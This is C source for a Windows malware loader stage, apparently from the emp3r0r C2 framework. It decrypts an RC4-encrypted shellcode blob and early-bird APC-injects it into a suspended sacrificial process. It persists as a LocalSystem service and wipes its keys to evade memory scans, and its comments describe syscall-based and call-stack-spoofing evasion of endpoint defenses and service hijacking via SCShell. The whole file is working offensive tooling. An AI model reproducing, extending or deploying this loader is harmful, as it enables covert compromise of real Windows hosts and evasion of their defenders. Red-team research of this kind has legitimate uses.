/*
 * staged_loader (stage) - Windows service that early-bird injects an
 * RC4-encrypted Donut sRDI blob or Crystal Palace PICO container into a
 * sacrificial process.
 *
 * This translation unit is compiled as an in-memory-only DLL: the stager
 * executable (stager.c) carries it RC4-encrypted in RCDATA resources,
 * reflectively maps it, and calls the exported Run() with the RC4-encrypted
 * blob and key.
 *
 * Run() decrypts the blob and spawns the sacrificial process (default
 * dllhost.exe) suspended, then "early birds" it: the blob is written to a
 * fresh RW region in the child, flipped to RX, and queued as a user APC on
 * the suspended primary thread. When the thread is resumed the APC runs the
 * blob before any of the sacrificial process's own code; a tiny trampoline
 * parks the primary thread afterwards so the process never reaches its own
 * (often short-lived) main routine. Donut blobs generated for emp3r0r use
 * RunThread/exit-thread, so the agent keeps running in its own thread inside
 * the parked sacrificial container.
 *
 * All injection syscalls go through indirect direct syscalls, and (on x64)
 * through the SilentMoonwalk desync spoofer so the call stack terminates in
 * kernel32!BaseThreadInitThunk instead of this module (see ../common/ntsys).
 *
 * The service behaves like an ordinary Windows service: it registers with
 * the SCM, reports SERVICE_RUNNING once the injection is done, and stays
 * resident until the SCM stops it. The agent runs in the sacrificial process
 * independently, so the loader process just idles in between. Install/start/
 * stop/delete it with the console commands below or with `sc`, or let
 * something like SCShell point an existing own-process service at it.
 *
 * The service name is only a placeholder: the SCM ignores the dispatch-table
 * name for SERVICE_WIN32_OWN_PROCESS services, so being started under an
 * arbitrary name (SCShell swaps the ImagePath of, say, defragsvc) still
 * registers and stops normally.
 *
 * Run from a console (i.e. StartServiceCtrlDispatcherW fails) the stager
 * acts as a small CLI, forwarding to Run:
 *   stager.exe --install     register the service (LocalSystem, demand start)
 *   stager.exe --uninstall   remove the service
 *   stager.exe --start       start the service
 *   stager.exe --stop        stop the service
 *   stager.exe --run         inject once in the foreground (debugging)
 */

#include "loader_internal.h"

wchar_t g_service_name[MAX_PATH]; /* exe basename, e.g. L"host" */
#if !defined(SELF_LOAD) || !defined(STAGED_LOADER_NO_SERVICE)
HANDLE g_stop_event = NULL; /* signaled by the control handler       */
#endif
#ifndef SELF_LOAD
HANDLE g_child = NULL; /* sacrificial process (kill on stop)    */
#endif

/* ------------------------------------------------------------------ utils */

/*
 * The stager hands us the RC4-encrypted blob and key it unpacked into
 * memory. They stay encrypted until an operation actually needs the blob,
 * so a memory scan of an idle stager does not reveal the shellcode.
 */
static const unsigned char *g_enc_payload = NULL;
static size_t g_enc_payload_len = 0;
static const unsigned char *g_key = NULL;
static size_t g_key_len = 0;

/* wipe_bytes zeroes a byte range even when it lives in read-only image data.
 * The page is made writable for the wipe and its previous protection is
 * restored. */
static void wipe_bytes(void *ptr, size_t len) {
  SYSTEM_INFO si;
  uintptr_t addr;
  uintptr_t start;
  uintptr_t end;
  DWORD page;
  DWORD old = 0;

  if (ptr == NULL || len == 0) {
    return;
  }
  GetSystemInfo(&si);
  page = si.dwPageSize != 0 ? si.dwPageSize : 4096u;
  addr = (uintptr_t)ptr;
  if (len > UINTPTR_MAX - addr) {
    return;
  }
  start = addr & ~((uintptr_t)page - 1);
  end = (addr + len + (uintptr_t)page - 1) & ~((uintptr_t)page - 1);
  if (!VirtualProtect((void *)start, (SIZE_T)(end - start), PAGE_READWRITE,
                      &old)) {
    return;
  }
  SecureZeroMemory(ptr, len);
  (void)VirtualProtect((void *)start, (SIZE_T)(end - start), old, &old);
}

/* The embedded ciphertext and RC4 key are only needed until the first
 * decrypted copy exists. Wiping both removes the at-rest recovery path from
 * the resident host and stage. */
void wipe_embedded_secrets(void) {
  if (g_key != NULL && g_key_len != 0) {
    wipe_bytes((void *)g_key, g_key_len);
  }
  if (g_enc_payload != NULL && g_enc_payload_len != 0) {
    wipe_bytes((void *)g_enc_payload, g_enc_payload_len);
  }
  g_key = NULL;
  g_key_len = 0;
  g_enc_payload = NULL;
  g_enc_payload_len = 0;
}

void free_payload(unsigned char *payload, size_t payload_len) {
  if (payload != NULL) {
    if (payload_len != 0) {
      SecureZeroMemory(payload, payload_len);
    }
    free(payload);
  }
}

/*
 * decrypt_payload returns a malloc'd buffer with the RC4-decrypted shellcode.
 * The ciphertext is copied before decryption. The caller wipes the embedded
 * ciphertext and key once this returns; decrypt_payload is a one-shot
 * operation.
 */
int decrypt_payload(unsigned char **payload, size_t *payload_len) {
  if (rc4_decrypt_alloc(g_enc_payload, g_enc_payload_len, g_key, g_key_len,
                        payload, payload_len) != 0) {
    LOG(L"cannot decrypt payload (blob %zu bytes, key %zu bytes)",
        g_enc_payload_len, g_key_len);
    return -1;
  }
  return 0;
}

/* self_load runs the blob in the loader process. Selected with
 * --inject self; the caller owns the thread for the life of the payload. */
#ifdef SELF_LOAD
int self_load(const unsigned char *payload, size_t payload_len) {
  void *base;
  DWORD old = 0;

  base = c2_win_alloc(NULL, payload_len, PAGE_READWRITE);
  if (base == NULL) {
    LOG(L"self-load: VirtualAlloc failed: %lu", GetLastError());
    return -1;
  }
  memcpy(base, payload, payload_len);
  if (!VirtualProtect(base, payload_len, PAGE_EXECUTE_READ, &old)) {
    LOG(L"self-load: VirtualProtect failed: %lu", GetLastError());
    c2_win_free(base);
    return -1;
  }
  FlushInstructionCache(GetCurrentProcess(), base, payload_len);

  LOG(L"self-load: entering PICO at %p", base);
  ((void(WINAPI *)(void *))base)(NULL);
  c2_win_free(base);
  return 0;
}
#endif /* SELF_LOAD */

/* run_once performs a single foreground run of the embedded blob. */
static int run_once(void) {
  unsigned char *payload = NULL;
  size_t payload_len = 0;
#ifdef SELF_LOAD
  int self_err;
#else
  DWORD err;
#endif

  if (decrypt_payload(&payload, &payload_len) != 0) {
    wipe_embedded_secrets();
    return 1;
  }
  wipe_embedded_secrets();
#ifdef SELF_LOAD
  self_err = self_load(payload, payload_len);
  free_payload(payload, payload_len);
  return self_err == 0 ? 0 : 1;
#else
  err = do_inject(payload, payload_len);
  free_payload(payload, payload_len);
  if (err != NO_ERROR) {
    LOG(L"injection failed (error %lu)", err);
    return 1;
  }
  return 0;
#endif
}

/* ------------------------------------------------------------------- main */

static int derive_service_name(void) {
  wchar_t *p;
  wchar_t *base;

  /* Console mode (--install/--run) addresses the service by the module
   * basename. When the SCM launches us as an own-process service the
   * dispatch-table name is ignored, so this placeholder is fine there too. */
  if (GetModuleFileNameW(NULL, g_service_name, MAX_PATH) == 0) {
    return -1;
  }
  base = g_service_name;
  for (p = g_service_name; *p != L'\0'; p++) {
    if (*p == L'\\' || *p == L'/') {
      base = p + 1;
    }
  }
  /* strip trailing ".exe" for a clean service name */
  if ((p = (wchar_t *)wl_wcsstr(base, L".exe")) != NULL && p[4] == L'\0') {
    *p = L'\0';
  }
  /* the dispatcher/SCM talk in basename terms */
  if (base != g_service_name) {
    memmove(g_service_name, base, (wl_wcslen(base) + 1) * sizeof(wchar_t));
  }
  return 0;
}

/*
 * Run is the stager's entry into the reflectively-mapped loader. The stager
 * owns argv and the blob/key buffers; they stay valid for the whole call.
 * argc counts the wide argv entries (argv[0] is the stager path).
 */
__declspec(dllexport) int __cdecl Run(int argc, wchar_t **argv,
                                      const unsigned char *enc_payload,
                                      size_t enc_payload_len,
                                      const unsigned char *key,
                                      size_t key_len) {
  int i;

  if (c2_win_api_init() != 0 || wl_winapi_init() != 0) {
    return 1;
  }
  if (argc < 0 || (argc > 0 && argv == NULL) ||
      (enc_payload == NULL && enc_payload_len != 0) ||
      (key == NULL && key_len != 0)) {
    return 1;
  }

  g_enc_payload = enc_payload;
  g_enc_payload_len = enc_payload_len;
  g_key = key;
  g_key_len = key_len;

  if (derive_service_name() != 0) {
    return 1;
  }

#ifndef STAGED_LOADER_NO_SERVICE
  {
    SERVICE_TABLE_ENTRYW table[2];

    /* If the SCM launched us, this blocks until the service stops. */
    memset(table, 0, sizeof(table));
    table[0].lpServiceName = g_service_name;
    table[0].lpServiceProc = service_main;
    if (StartServiceCtrlDispatcherW(table)) {
      return 0;
    }
    if (GetLastError() != ERROR_FAILED_SERVICE_CONTROLLER_CONNECT) {
      LOG(L"StartServiceCtrlDispatcherW failed: %lu", GetLastError());
      return 1;
    }
  }
#endif

  /* Console mode. */
  for (i = 1; i < argc; i++) {
#ifndef STAGED_LOADER_NO_SERVICE
    if (wl_wcscmp(argv[i], L"--install") == 0) {
      return service_install();
    }
    if (wl_wcscmp(argv[i], L"--uninstall") == 0) {
      return service_uninstall();
    }
    if (wl_wcscmp(argv[i], L"--start") == 0) {
      return service_start_stop(1);
    }
    if (wl_wcscmp(argv[i], L"--stop") == 0) {
      return service_start_stop(0);
    }
#endif
    if (wl_wcscmp(argv[i], L"--run") == 0) {
      return run_once();
    }
    if (wl_wcscmp(argv[i], L"--help") == 0 || wl_wcscmp(argv[i], L"-h") == 0 ||
        wl_wcscmp(argv[i], L"help") == 0) {
      print_usage();
      return 0;
    }
  }
#ifndef STAGED_LOADER_NO_SERVICE
  print_usage();
  return 0;
#else
  /* Non-service host: a bare invocation performs one injection. Unrecognised
   * flags do nothing. */
  if (argc <= 1) {
    return run_once();
  }
  return 0;
#endif
}
